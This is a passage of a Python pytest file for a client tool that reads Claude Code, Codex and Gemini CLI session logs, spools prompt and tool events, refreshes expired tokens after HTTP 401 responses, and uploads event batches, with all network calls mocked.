    auth_url = f"{server}/api/v3/auth/anonymous"

    class _FakeResp:
        def __init__(self, status: int, payload: Dict[str, Any]) -> None:
            self.status = status
            self._body = json.dumps(payload).encode("utf-8")

        def read(self) -> bytes:
            return self._body

        def __enter__(self) -> "_FakeResp":
            return self

        def __exit__(self, *args: Any) -> bool:
            return False

    save_config(
        {
            "server_url": server,
            "device_id": "dev_spool_401",
            "api_token": "pq_stale_spool_tok",
            "token": "pq_stale_spool_tok",
        }
    )

    spool = SpoolDB(isolated_env / ".promptyq" / "spool.sqlite3")
    spool.enqueue_event(
        {
            "id": "ev_401_recover_1",
            "event_type": "prompt_submitted",
            "session_id": "sess_spool_1",
            "timestamp": "2026-12-23T00:00:00+00:00",
            "payload": {"text": "hello"},
        }
    )

    requests_seen: List[Dict[str, Any]] = []
    batch_attempts = 0

    def _mock_urlopen(req: Any, timeout: float = 5.0):
        nonlocal batch_attempts
        url = req.full_url
        auth_hdr = req.get_header("Authorization")
        requests_seen.append({"url": url, "authorization": auth_hdr})
        if url == batch_url:
            batch_attempts += 1
            if batch_attempts == 1:
                assert auth_hdr == "Bearer pq_stale_spool_tok"
                raise HTTPError(url, 401, "Unauthorized", hdrs=None, fp=io.BytesIO(b'{"detail":"invalid"}'))
            assert auth_hdr == "Bearer pq_fresh_spool_tok"
            return _FakeResp(200, {"accepted": 1})
        if url == auth_url:
            return _FakeResp(200, {"token": "pq_fresh_spool_tok", "user_id": "anon_spool_fresh"})
        raise AssertionError(f"Unexpected URL: {url}")

    monkeypatch.setattr(pq_hooks, "urlopen", _mock_urlopen)

    flushed = pq_hooks.flush_spool(spool, endpoint=batch_url)
    assert flushed == 1
    assert spool.pending_event_count() == 0
    assert [r["url"] for r in requests_seen] == [batch_url, auth_url, batch_url]
    assert requests_seen[2]["authorization"] == "Bearer pq_fresh_spool_tok"

    cfg = load_config()
    assert cfg["api_token"] == "pq_fresh_spool_tok"
    assert cfg["token"] == "pq_fresh_spool_tok"
    assert stat.S_IMODE(config_path().stat().st_mode) == 0o600

    # With explicit PROMPTYQ_ACCESS_TOKEN set in env: 401 must NOT be swallowed or auto-refreshed
    monkeypatch.setenv("PROMPTYQ_ACCESS_TOKEN", "explicit_tok")
    spool.enqueue_event(
        {
            "id": "ev_401_explicit_env_2",
            "event_type": "prompt_submitted",
            "session_id": "sess_spool_2",
            "timestamp": "2026-12-23T00:01:00+00:00",
            "payload": {"text": "explicit env token"},
        }
    )

    env_requests: List[Dict[str, Any]] = []

    def _mock_urlopen_env(req: Any, timeout: float = 5.0):
        url = req.full_url
        env_requests.append({"url": url, "authorization": req.get_header("Authorization")})
        if url == auth_url:
            raise AssertionError("Should not call anonymous auth when PROMPTYQ_ACCESS_TOKEN is set")
        raise HTTPError(url, 401, "Unauthorized", hdrs=None, fp=io.BytesIO(b'{"detail":"invalid"}'))

    monkeypatch.setattr(pq_hooks, "urlopen", _mock_urlopen_env)

    with pytest.raises(HTTPError) as exc_info:
        pq_hooks.flush_spool(spool, endpoint=batch_url)
    assert exc_info.value.code == 401
    assert len(env_requests) == 1
    assert env_requests[0]["url"] == batch_url
    assert env_requests[0]["authorization"] == "Bearer explicit_tok"
    assert spool.pending_event_count() == 1


def test_pq_score_auto_recovers_from_http_401_once_and_tail_max_age_days_flag(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from promptyq_client.pq_hooks import config_path, load_config, save_config
    from promptyq_client.pq_tailer import TailStats

    server = "https://v3.92-5-14-65.sslip.io"
    save_config(
        {
            "server_url": server,
            "device_id": "dev_score_401",
            "api_token": "pq_stale_score_tok",
            "token": "pq_stale_score_tok",
        }
    )

    mini_calls: List[Dict[str, Any]] = []
    post_calls: List[Dict[str, Any]] = []

    def _mock_get(url: str, *, timeout: float = 5.0, token: str | None = None, extra_headers=None):
        mini_calls.append({"url": url, "token": token})
        if len(mini_calls) == 1:
            assert token == "pq_stale_score_tok"
            return 401, {"detail": "expired"}, "HTTP 401"
        assert token == "pq_fresh_score_tok"
        return (
            200,
            {
                "project": {"id": "proj_score_1", "name": "demo-repo"},
                "coach_view": {
                    "overall_score": 87,
                    "efficiency_score": 82,
                    "waste_pct": 12,
                },
            },
            None,
        )

    def _mock_post(url: str, payload: Dict[str, Any], *, timeout: float = 5.0, token: str | None = None, extra_headers=None):
        post_calls.append({"url": url, "payload": dict(payload)})
        return 200, {"token": "pq_fresh_score_tok", "user_id": "anon_score_fresh"}, None

    monkeypatch.setattr(cli, "_http_get_json", _mock_get)
    monkeypatch.setattr(cli, "_http_post_json", _mock_post)

    rc_score = cli.main(["score", "--home-dir", str(isolated_env), "--project", "proj_score_1"])
    assert rc_score == 0
    score_out = capsys.readouterr().out
    assert "87/100" in score_out
    assert len(mini_calls) == 2
    assert all("/api/v3/me/mini" in c["url"] for c in mini_calls)
    assert len(post_calls) == 1
    assert post_calls[0]["url"] == f"{server}/api/v3/auth/anonymous"

    cfg = load_config()
    assert cfg["api_token"] == "pq_fresh_score_tok"
    assert cfg["token"] == "pq_fresh_score_tok"
    assert stat.S_IMODE(config_path().stat().st_mode) == 0o600

    # Verify `pq tail --once --max-age-days 7` forwards max_age_days=7 into tail_once
    captured_tail_kwargs: Dict[str, Any] = {}

    def _fake_tail_once(**kwargs: Any) -> TailStats:
        captured_tail_kwargs.update(kwargs)
        return TailStats()

    monkeypatch.setattr(cli, "tail_once", _fake_tail_once)

    rc_tail = cli.main(["tail", "--once", "--max-age-days", "7", "--home-dir", str(isolated_env), "--json"])
    assert rc_tail == 0
    _ = json.loads(capsys.readouterr().out)
    assert captured_tail_kwargs.get("max_age_days") == 7


def test_spool_drain_exceeds_2500_events_in_single_tail_and_flush(isolated_env: Path, tmp_path: Path) -> None:
    from promptyq_client import pq_tailer
    from promptyq_client.pq_hooks import flush_spool
    from promptyq_client.pq_run import SpoolDB

    spool = SpoolDB(tmp_path / "drain_spool.sqlite3")
    for idx in range(3200):
        spool.enqueue_event(
            {
                "id": f"ev-drain-{idx}",
                "session_id": "s-drain",
                "user_id": "u-drain",
                "turn_index": idx,
                "event_type": "tool_started",
                "timestamp": "2026-12-23T12:00:00Z",
                "payload": {"tool_name": "Read"},
            }
        )
    assert spool.pending_event_count() == 3200

    uploaded: list[int] = []

    def _sender(_target: str, body: bytes, _timeout: float) -> None:
        batch = json.loads(body.decode("utf-8"))
        uploaded.append(len(batch))

    stats = pq_tailer.tail_once(
        claude_dir=tmp_path / "empty_claude",
        codex_dir=tmp_path / "empty_codex",
        gemini_dir=tmp_path / "empty_gemini",
        offset_db=pq_tailer.TailerOffsetDB(tmp_path / "offsets.sqlite3"),
        spool=spool,
        flush=True,
        endpoint="http://127.0.0.1:8765/events/batch",
        token="tok",
        sender=_sender,
    )
    assert stats.events_flushed == 3200
    assert stats.events_pending == 0
    assert spool.pending_event_count() == 0
    assert sum(uploaded) == 3200

    # Also verify flush_spool(max_batches=None) drains multi-batch spools completely
    for idx in range(450):
        spool.enqueue_event(
            {
                "id": f"ev-flush-{idx}",
                "session_id": "s-drain2",
                "user_id": "u-drain",
                "turn_index": idx,
                "event_type": "tool_started",
                "timestamp": "2026-12-23T12:01:00Z",
                "payload": {"tool_name": "Read"},
            }
        )
    flushed = flush_spool(
        spool,
        endpoint="http://127.0.0.1:8765/events/batch",
        token="tok",
        batch_size=100,
        max_batches=None,
        max_seconds=30.0,
        sender=_sender,
    )
    assert flushed == 450
    assert spool.pending_event_count() == 0


def test_tailer_excludes_non_human_and_subagent_prompts_across_all_three_agents(
    isolated_env: Path, tmp_path: Path
) -> None:
    from promptyq_client import pq_tailer
    from promptyq_client.pq_run import SpoolDB

    repo = tmp_path / "demo_proj"
    repo.mkdir()
    spool = SpoolDB(tmp_path / "filter_spool.sqlite3")
    odb = pq_tailer.TailerOffsetDB(tmp_path / "filter_offsets.sqlite3")

    # 1. Claude Code main + subagent
    claude_proj = tmp_path / "claude" / "-demo-proj"
    sub_dir = claude_proj / "sess-main-1" / "subagents"
    sub_dir.mkdir(parents=True)
    main_file = claude_proj / "sess-main-1.jsonl"
    sub_file = sub_dir / "agent-sub-abc.jsonl"

    main_recs = [
        # isMeta=true wrapper -> MUST NOT emit prompt_submitted
        {"type": "user", "isMeta": True, "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:00Z", "message": {"role": "user", "content": "<system-reminder>cwd changed</system-reminder>"}},
        # isCompactSummary=true -> MUST NOT emit prompt_submitted
        {"type": "user", "isCompactSummary": True, "isVisibleInTranscriptOnly": True, "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:01Z", "message": {"role": "user", "content": "This session is being continued from a previous conversation..."}},
        # IDE-only tag with no human text -> emits file_viewed, MUST NOT emit prompt_submitted
        {"type": "user", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:02Z", "message": {"role": "user", "content": "<ide_opened_file>The user opened the file app.py</ide_opened_file>"}},
        # Background task notification -> MUST NOT emit prompt_submitted
        {"type": "user", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:03Z", "message": {"role": "user", "content": "<task-notification><task-id>abc</task-id>done</task-notification>"}},
        # Local meta slash command (/model) -> emits slash_command_invoked, MUST NOT emit prompt_submitted
        {"type": "user", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:04Z", "message": {"role": "user", "content": "<command-name>/model</command-name><command-args>sonnet</command-args>"}},
        # Claude Desktop internal api-request-blob with nested message.role=user and NO timestamp -> MUST NOT emit prompt_submitted
        {"type": "api-request-blob", "sessionId": "sess-main-1", "hash": "deadbeef",
         "message": {"role": "user", "content": "Old historical message replayed in api-request-blob"}},
        {"type": "api-request-blob", "sessionId": "sess-main-1", "hash": "deadbee2",
         "message": {"role": "assistant", "content": [{"type": "text", "text": "Old assistant blob"}]}},
        # Real human prompt WITH <ide_opened_file> prefix -> MUST emit prompt_submitted
        {"type": "user", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:10Z", "message": {"role": "user", "content": "<ide_opened_file>The user opened the file app.py</ide_opened_file>\nFix the retry bug in app.py"}},
        # Real human prompt WITH <pasted_content> -> MUST emit prompt_submitted
        {"type": "user", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:01:00Z", "message": {"role": "user", "content": '<pasted_content id="1">Traceback line 42</pasted_content>\nWhy is this failing?'}},
    ]
    main_file.write_text("\n".join(json.dumps(r) for r in main_recs) + "\n", encoding="utf-8")

    sub_recs = [
        {"type": "user", "isSidechain": True, "agentId": "sub-abc", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:12Z", "message": {"role": "user", "content": "Investigate retry loop and patch src/retry.py"}},
        {"type": "assistant", "isSidechain": True, "agentId": "sub-abc", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:25Z",
         "message": {"id": "sub_msg_1", "model": "claude-sonnet-4-5", "role": "assistant",
                     "content": [
                         {"type": "tool_use", "id": "tu-sub-1", "name": "Read", "input": {"file_path": "src/retry.py"}},
                         {"type": "tool_use", "id": "tu-sub-2", "name": "Edit", "input": {"file_path": "src/retry.py"}},
                     ],
                     "usage": {"input_tokens": 100, "cache_read_input_tokens": 5000, "output_tokens": 200}}},
        {"type": "user", "isSidechain": True, "agentId": "sub-abc", "sessionId": "sess-main-1", "cwd": str(repo),
         "timestamp": "2026-12-23T10:00:30Z",
         "message": {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "tu-sub-1", "content": "ok", "is_error": False}]}},
    ]
    sub_file.write_text("\n".join(json.dumps(r) for r in sub_recs) + "\n", encoding="utf-8")

    # 2. Codex CLI main + guardian subagent + thread_spawn subagent
    codex_dir = tmp_path / "codex"
    codex_dir.mkdir()
    (codex_dir / "rollout-main.jsonl").write_text(
        "\n".join(json.dumps(r) for r in [
            {"type": "session_meta", "timestamp": "2026-12-23T10:02:00Z", "payload": {"id": "cx-main", "cwd": str(repo), "source": "vscode"}},
            {"type": "response_item", "timestamp": "2026-12-23T10:02:01Z",
             "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "# AGENTS.md instructions for /repo\nFollow rules."}]}},
            {"type": "response_item", "timestamp": "2026-12-23T10:02:02Z",
             "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "<external_codex_apps_open_page>{}</external_codex_apps_open_page>"}]}},
            {"type": "event_msg", "timestamp": "2026-12-23T10:02:05Z",
             "payload": {"type": "user_message", "message": "Add unit tests for parser.py"}},
        ]) + "\n",
        encoding="utf-8",
    )
    (codex_dir / "rollout-guardian.jsonl").write_text(
        "\n".join(json.dumps(r) for r in [
            {"type": "session_meta", "timestamp": "2026-12-23T10:02:06Z",
             "payload": {"id": "cx-guard", "cwd": str(repo), "source": {"subagent": {"other": "guardian"}}}},
            {"type": "response_item", "timestamp": "2026-12-23T10:02:07Z",
             "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": "Assess safety of action"}]}},
        ]) + "\n",
        encoding="utf-8",
    )
    (codex_dir / "rollout-child.jsonl").write_text(
        "\n".join(json.dumps(r) for r in [
            {"type": "session_meta", "timestamp": "2026-12-23T10:02:10Z",
             "payload": {"id": "cx-child", "cwd": str(repo), "source": {"subagent": {"thread_spawn": {"parent_thread_id": "cx-main"}}}}},
            {"type": "event_msg", "timestamp": "2026-12-23T10:02:11Z",
             "payload": {"type": "user_message", "message": "Subagent task prompt should not be user prompt"}},
            {"type": "response_item", "timestamp": "2026-12-23T10:02:18Z",
             "payload": {"type": "function_call", "call_id": "c1", "name": "edit_file", "arguments": json.dumps({"path": "parser.py"})}},
        ]) + "\n",
        encoding="utf-8",
    )

    # 3. Gemini CLI with subagent + isMeta + IDE-only + real user prompt
    gem_dir = tmp_path / "gemini" / "proj" / "chats"
    gem_dir.mkdir(parents=True)
    (gem_dir / "session-g1.jsonl").write_text(
        "\n".join(json.dumps(r) for r in [
            {"type": "user", "kind": "subagent", "status": "completed", "sessionId": "gem-1", "cwd": str(repo),
             "timestamp": "2026-12-23T10:03:00Z", "content": "Subagent prompt in Gemini"},
            {"type": "user", "isMeta": True, "sessionId": "gem-1", "cwd": str(repo),
             "timestamp": "2026-12-23T10:03:01Z", "content": "Meta injection"},
            {"type": "user", "sessionId": "gem-1", "cwd": str(repo),
             "timestamp": "2026-12-23T10:03:02Z", "content": "<ide_opened_file>main.py</ide_opened_file>"},
            {"type": "user", "sessionId": "gem-1", "cwd": str(repo),
             "timestamp": "2026-12-23T10:03:05Z", "content": "Refactor cache invalidation"},
        ]) + "\n",
        encoding="utf-8",
    )

    pq_tailer.tail_once(
        claude_dir=tmp_path / "claude",
        codex_dir=codex_dir,
        gemini_dir=tmp_path / "gemini",
        offset_db=odb,
        spool=spool,
        flush=False,
    )
    events = spool.fetch_events(limit=500)
    prompts = [e for e in events if e["event_type"] == "prompt_submitted"]
    prompt_texts = [e["payload"]["text"] for e in prompts]

    # Exactly 4 real human prompts total: 2 Claude, 1 Codex, 1 Gemini!
    assert len(prompts) == 4, f"Unexpected prompts: {prompt_texts}"
    assert any("Fix the retry bug in app.py" in t for t in prompt_texts)
    assert any("Why is this failing?" in t for t in prompt_texts)
    assert any("Add unit tests for parser.py" in t for t in prompt_texts)
    assert any("Refactor cache invalidation" in t for t in prompt_texts)
    assert not any("Investigate retry loop" in t for t in prompt_texts)
    assert not any("Assess safety of action" in t for t in prompt_texts)
    assert not any("Subagent task prompt" in t for t in prompt_texts)
    assert not any("Subagent prompt in Gemini" in t for t in prompt_texts)

    # Verify Claude subagent emitted structured subagent_started + subagent_stopped linked to parent session
    claude_sub_stopped = [
        e for e in events
        if e["event_type"] == "subagent_stopped" and e["session_id"] == "sess-main-1" and e["payload"].get("agent_id") == "sub-abc"
    ]
    assert len(claude_sub_stopped) == 1
    p_sub = claude_sub_stopped[0]["payload"]
    assert p_sub["started_at"].startswith("2026-12-23T10:00:12")
    assert p_sub["stopped_at"].startswith("2026-12-23T10:00:30")
    assert p_sub["edited_files"] == ["src/retry.py"]
    assert p_sub["read_files"] == ["src/retry.py"]
    assert p_sub["tool_calls"] == 2
    assert p_sub["tool_errors"] == 0
    assert p_sub["usage"]["cache_read_tokens"] == 5000

    # Verify Codex thread_spawn subagent linked to cx-main
    codex_sub_stopped = [
        e for e in events
        if e["event_type"] == "subagent_stopped" and e["session_id"] == "cx-main" and e["payload"].get("agent_id") == "cx-child"
    ]
    assert len(codex_sub_stopped) == 1
    assert codex_sub_stopped[0]["payload"]["edited_files"] == ["parser.py"]

    # Verify Codex custom_tool_call apply_patch raw patch extracts edited_files cleanly
    (codex_dir / "rollout-patch-child.jsonl").write_text(
        "\n".join(json.dumps(r) for r in [
            {"type": "session_meta", "timestamp": "2026-12-23T10:02:12Z",
             "payload": {"id": "cx-patch-child", "cwd": str(repo), "source": {"subagent": {"thread_spawn": {"parent_thread_id": "cx-main"}}}}},
            {"type": "response_item", "timestamp": "2026-12-23T10:02:19Z",
             "payload": {"type": "custom_tool_call", "call_id": "c2", "name": "apply_patch",
                         "input": "*** Begin Patch\n*** Update File: src/app.py\n@@\n-x=1\n+x=2\n*** End Patch\n"}},
        ]) + "\n",
        encoding="utf-8",
    )
    pq_tailer.tail_once(
        claude_dir=tmp_path / "claude",
        codex_dir=codex_dir,
        gemini_dir=tmp_path / "gemini",
        offset_db=odb,
        spool=spool,
        flush=False,
    )
    events2 = spool.fetch_events(limit=500)
    patch_stopped = [
        e for e in events2
        if e["event_type"] == "subagent_stopped" and e["payload"].get("agent_id") == "cx-patch-child"
    ]
    assert len(patch_stopped) == 1
    assert patch_stopped[0]["payload"]["edited_files"] == ["src/app.py"]








